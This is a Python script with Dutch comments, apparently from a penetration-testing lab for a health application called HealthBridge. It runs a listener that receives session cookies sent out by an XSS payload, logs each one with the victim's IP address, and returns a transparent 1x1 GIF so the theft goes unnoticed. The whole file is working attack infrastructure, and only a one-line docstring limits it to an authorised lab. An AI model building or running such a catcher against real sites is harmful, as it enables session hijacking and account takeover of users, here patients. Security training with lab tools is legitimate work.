#!/usr/bin/env python3
"""
cookie_catcher.py — Aanvaller-listener voor XSS session capture (HealthBridge-lab)
=================================================================================
Een minimale HTTP-server die exfiltratie van session-cookies opvangt. De
XSS-payload in de applicatie stuurt `document.cookie` naar /steal; deze server
logt elke binnenkomende cookie naar het scherm en naar captured_cookies.log.

Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.

Gebruik:
  python cookie_catcher.py                 # luistert op 0.0.0.0:9000
  python cookie_catcher.py --port 9000
"""
import argparse
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

LOGFILE = "captured_cookies.log"


class CatchHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        cookie = (q.get("c") or q.get("cookie") or [""])[0]
        if cookie:
            stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            line = f"[{stamp}] {self.client_address[0]} -> {cookie}"
            print("\033[91m[CAPTURED]\033[0m", line)
            with open(LOGFILE, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        # 1x1 transparante GIF terug, zodat <img>-exfiltratie niet opvalt
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.end_headers()
        self.wfile.write(b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\x00\x00\x00!"
                         b"\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01"
                         b"\x00\x00\x02\x02D\x01\x00;")

    def log_message(self, *a):  # onderdruk standaard access-log
        pass


def main():
    ap = argparse.ArgumentParser(description="XSS cookie catcher")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=9000)
    a = ap.parse_args()
    print(f"[*] Cookie catcher luistert op http://{a.host}:{a.port}/steal")
    print(f"[*] Vangsten worden gelogd naar {LOGFILE}\n")
    ThreadingHTTPServer((a.host, a.port), CatchHandler).serve_forever()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Gestopt.")
